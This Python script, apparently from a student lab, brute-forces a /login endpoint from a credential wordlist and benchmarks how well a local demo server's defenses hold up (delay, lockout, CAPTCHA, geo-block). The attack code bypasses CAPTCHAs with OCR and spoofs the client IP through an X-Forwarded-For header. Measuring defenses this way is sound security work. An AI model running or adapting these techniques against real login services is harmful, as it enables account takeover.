import requests
import os
import time
import re
import sys
import io

os.system('cls')
BANNER = r"""
  ██████  ██████  ██████  ██████  ██    ██ ████████ ███████
 ██       ██      ██   ██ ██   ██ ██    ██    ██    ██
 ╚█████   ██      ██████  ██████  ██    ██    ██    █████
      ██  ██      ██   ██ ██   ██ ██    ██    ██    ██
 ██████   ██████  ██████  ██   ██  ██████     ██    ███████
                                      brute force tool v0.1
"""

BASE = os.environ.get("TARGET", "http://127.0.0.1:5000")
URL  = f"{BASE}/login"

BENCH_WORDLIST = os.path.join(os.path.dirname(os.path.abspath(__file__)), "wordlist_benchmark.txt")
CAPTCHA_CHARS  = "ABCDEFGHJKLMNPQRTUVWXYZ23456789"

_ocr_reader = None

def _get_ocr_reader():
    global _ocr_reader
    if _ocr_reader is None:
        try:
            import warnings, logging
            warnings.filterwarnings("ignore")
            logging.getLogger("easyocr").setLevel(logging.ERROR)
            import easyocr
            _ocr_reader = easyocr.Reader(['en'], gpu=False, verbose=False)
        except ImportError:
            print("[!] easyocr nu e instalat. Ruleaza: pip install easyocr")
            sys.exit(1)
    return _ocr_reader

def solve_captcha(token):
    try:
        from PIL import Image, ImageEnhance
        import numpy as np
        r   = requests.get(f"{BASE}/captcha/image/{token}", timeout=5)
        img = Image.open(io.BytesIO(r.content)).convert("RGB")
        # scalare 3x si contrast crescut pentru a imbunatati detectia OCR
        img = img.resize((img.width * 3, img.height * 3), Image.LANCZOS)
        img = ImageEnhance.Contrast(img).enhance(2.0)
        results = _get_ocr_reader().readtext(
            __import__('numpy').array(img), detail=0, allowlist=CAPTCHA_CHARS
        )
        return ''.join(results).upper().replace(' ', '')[:5]
    except Exception:
        return ""

def _load_bench_creds():
    with open(BENCH_WORDLIST, "r") as f:
        return [line.strip() for line in f if line.strip() and ":" in line]

def _server_reset():
    requests.post(f"{BASE}/reset-lockout", timeout=3)
    requests.post(f"{BASE}/auto/reset",    timeout=3)
    state = requests.get(f"{BASE}/defense-state", timeout=3).json()
    for name, active in state.items():
        if active:
            requests.post(f"{BASE}/toggle/{name}", timeout=3)
    if requests.get(f"{BASE}/auto/state", timeout=3).json()["active"]:
        requests.post(f"{BASE}/auto/toggle", timeout=3)
    for item in requests.get(f"{BASE}/geo/list", timeout=3).json():
        requests.post(f"{BASE}/geo/remove", json={"prefix": item["prefix"]}, timeout=3)

def _enable(name):
    if name == "auto":
        if not requests.get(f"{BASE}/auto/state", timeout=3).json()["active"]:
            requests.post(f"{BASE}/auto/toggle", timeout=3)
    else:
        if not requests.get(f"{BASE}/defense-state", timeout=3).json().get(name, False):
            requests.post(f"{BASE}/toggle/{name}", timeout=3)

def _run_attack(use_captcha_solver=False):
    attempts = passed = delayed = blocked = 0
    found    = False
    found_at = None
    start    = time.time()

    for entry in _load_bench_creds():
        username, password = entry.split(":", 1)
        try:
            payload = {"username": username, "password": password}

            if use_captcha_solver:
                solved = False
                for _ in range(3):
                    token  = requests.get(f"{BASE}/captcha", timeout=3).json()["token"]
                    payload["captcha_token"]  = token
                    payload["captcha_answer"] = solve_captcha(token)
                    r = requests.post(URL, json=payload, timeout=5)
                    attempts += 1
                    if r.status_code != 403:
                        solved = True
                        break
                if not solved:
                    blocked += 1
                    continue
            else:
                r = requests.post(URL, json=payload, timeout=5)
                attempts += 1

            if r.status_code == 200:
                found    = True
                found_at = attempts
                break
            elif r.status_code == 401:
                passed += 1
            elif r.status_code == 429:
                delayed += 1
            else:
                blocked += 1
                if not use_captcha_solver:
                    break
        except Exception:
            break

    return {
        "attempts": attempts,
        "passed":   passed,
        "delayed":  delayed,
        "blocked":  blocked,
        "found":    found,
        "found_at": found_at,
        "elapsed":  round(time.time() - start, 2),
    }

def run_benchmark():
    print("\n[*] Verific conexiunea cu serverul...")
    try:
        requests.get(f"{BASE}/defense-state", timeout=3)
    except Exception:
        print(f"[!] Serverul nu raspunde la {BASE}")
        print("[!] Porneste server.py inainte de a rula benchmark-ul.")
        sys.exit(1)

    print("[*] Server OK. Incep benchmark-ul...\n")

    def geo_setup():
        _enable("geo")
        requests.post(f"{BASE}/geo/add", json={"prefix": "127.0.0.1"}, timeout=3)

    def auto_setup(profile):
        requests.post(f"{BASE}/auto/profile", json={"name": profile}, timeout=3)
        _enable("auto")

    scenarios = [
        ("Fara aparare",   lambda: None,                      False),
        ("Delay",          lambda: _enable("delay"),          False),
        ("Lockout",        lambda: _enable("lockout"),        False),
        ("CAPTCHA",        lambda: _enable("captcha"),        False),
        ("CAPTCHA+solver", lambda: _enable("captcha"),        True),
        ("Geo-block",      geo_setup,                         False),
        ("Auto (Agresiv)", lambda: auto_setup("agresiv"),     False),
        ("Auto (Usor)",    lambda: auto_setup("usor"),        False),
    ]

    results = []
    for name, setup, with_solver in scenarios:
        if with_solver:
            print(f"  → {name}...")
            print(f"     [*] se incarca modelul OCR...", end=" ", flush=True)
            _get_ocr_reader()
            print("gata.")
            print(f"     [*] ruleaza atac...", end=" ", flush=True)
        else:
            print(f"  → {name}...", end=" ", flush=True)
        _server_reset()
        setup()
        r = _run_attack(use_captcha_solver=with_solver)
        r["scenario"] = name
        results.append(r)

        if r["found"]:
            status = f"parola gasita la incercarea #{r['found_at']}"
        elif r["blocked"]:
            status = f"blocat la incercarea #{r['attempts']}"
        elif r["delayed"]:
            status = f"lista epuizata, {r['delayed']} cereri intarziate"
        else:
            status = "lista epuizata fara blocare"
        print(f"{status}  ({r['elapsed']}s)")

    _server_reset()

    W = 74
    print("\n" + "=" * W)
    print(f"  {'Aparare':<14} {'Incercari':>10} {'Trecute':>8} {'Intarziate':>11} {'Blocate':>8}  Rezultat")
    print("=" * W)
    for r in results:
        if r["found"]:
            rez = f"parola gasita la #{r['found_at']}"
        elif r["delayed"]:
            rez = "parola nu a fost gasita, atac incetinit semnificativ"
        elif r["blocked"]:
            rez = f"blocat definitiv la #{r['attempts']}"
        else:
            rez = "lista epuizata"
        print(f"  {r['scenario']:<14} {r['attempts']:>10} {r['passed']:>8} {r['delayed']:>11} {r['blocked']:>8}  {rez}")
    print("=" * W)
    print()

def run_interactive(use_captcha_solver=False):
    while True:
        fisier = input("Introdu numele fisierului cu credentiale (ex. wordlist.txt): ").strip()
        if os.path.isfile(fisier):
            break
        print(f"  [!] Fisierul '{fisier}' nu a fost gasit. Incearca din nou.\n")

    spoof_ip = input("Simuleaza IP strain? (lasa gol pentru nu): ").strip() or None

    with open(fisier, "r") as f:
        credentials = [line.strip() for line in f if line.strip() and ":" in line]

    print(f"[*] Credentiale incarcate: {len(credentials)}")
    print(f"[*] Tinta: {URL}")
    if use_captcha_solver:
        print("[*] Mod CAPTCHA solver activ, OCR pornit la prima nevoie")
    print("-" * 50)

    start_time     = time.time()
    success_count  = failed_count = blocked_count = delay_count = captcha_count = 0

    for entry in credentials:
        username, password = entry.split(":", 1)

        while True:
            try:
                headers = {"X-Forwarded-For": spoof_ip} if spoof_ip else {}
                payload = {"username": username, "password": password}

                if use_captcha_solver:
                    token  = requests.get(f"{BASE}/captcha", timeout=3).json()["token"]
                    answer = solve_captcha(token)
                    payload["captcha_token"]  = token
                    payload["captcha_answer"] = answer

                response = requests.post(URL, json=payload, headers=headers)

                try:
                    data = response.json()
                    msg  = data.get("error", "") or data.get("message", "")
                except Exception:
                    msg = response.text

                if "Bine ai venit!" in msg:
                    print(f"[SUCCESS] {username}:{password}")
                    success_count += 1
                    break
                elif response.status_code == 403 and "CAPTCHA" in msg:
                    if use_captcha_solver:
                        captcha_count += 1
                        print(f"[CAPTCHA] {username}:{password}  -> solver a gresit, reincerc...")
                        # reincearca cu token nou
                    else:
                        print(f"[CAPTCHA] {username}:{password}  -> server cere CAPTCHA, atacul oprit")
                        blocked_count += 1
                        break
                elif response.status_code == 403:
                    match = re.search(r"(\d+)s", msg)
                    wait  = int(match.group(1)) if match else 5
                    print(f"[LOCKOUT] {username}:{password}  -> {msg}  | astept {wait}s...")
                    blocked_count += 1
                    time.sleep(wait)
                elif response.status_code == 429:
                    match = re.search(r"(\d+\.?\d*)s", msg)
                    wait  = float(match.group(1)) if match else 2
                    print(f"[DELAY]   {username}:{password}  -> {msg}  | astept {wait}s...")
                    delay_count += 1
                    time.sleep(wait)
                else:
                    print(f"[FAILED]  {username}:{password}")
                    failed_count += 1
                    break

            except Exception as e:
                print(f"[ERROR]   {username}:{password} -> {e}")
                break

    elapsed = round(time.time() - start_time, 1)
    print("-" * 50)
    print(f"[*] Atac finalizat in {elapsed}s")
    captcha_info = f"  |  CAPTCHA rezolvate: {captcha_count}" if use_captcha_solver else ""
    print(f"[*] Success: {success_count}  |  Failed: {failed_count}  |  Lockout-uri: {blocked_count}  |  Delay-uri: {delay_count}{captcha_info}")


print(BANNER)

if "--benchmark" in sys.argv:
    run_benchmark()
else:
    print("  [1] Attack")
    print("  [2] Attack + CAPTCHA solver")
    print("  [3] Benchmark")
    print()
    while True:
        choice = input("  Alege optiunea: ").strip()
        if choice == "1":
            print()
            run_interactive(use_captcha_solver=False)
            break
        elif choice == "2":
            print()
            run_interactive(use_captcha_solver=True)
            break
        elif choice == "3":
            run_benchmark()
            break
        else:
            print("  [!] Optiune invalida. Alege 1, 2 sau 3.")
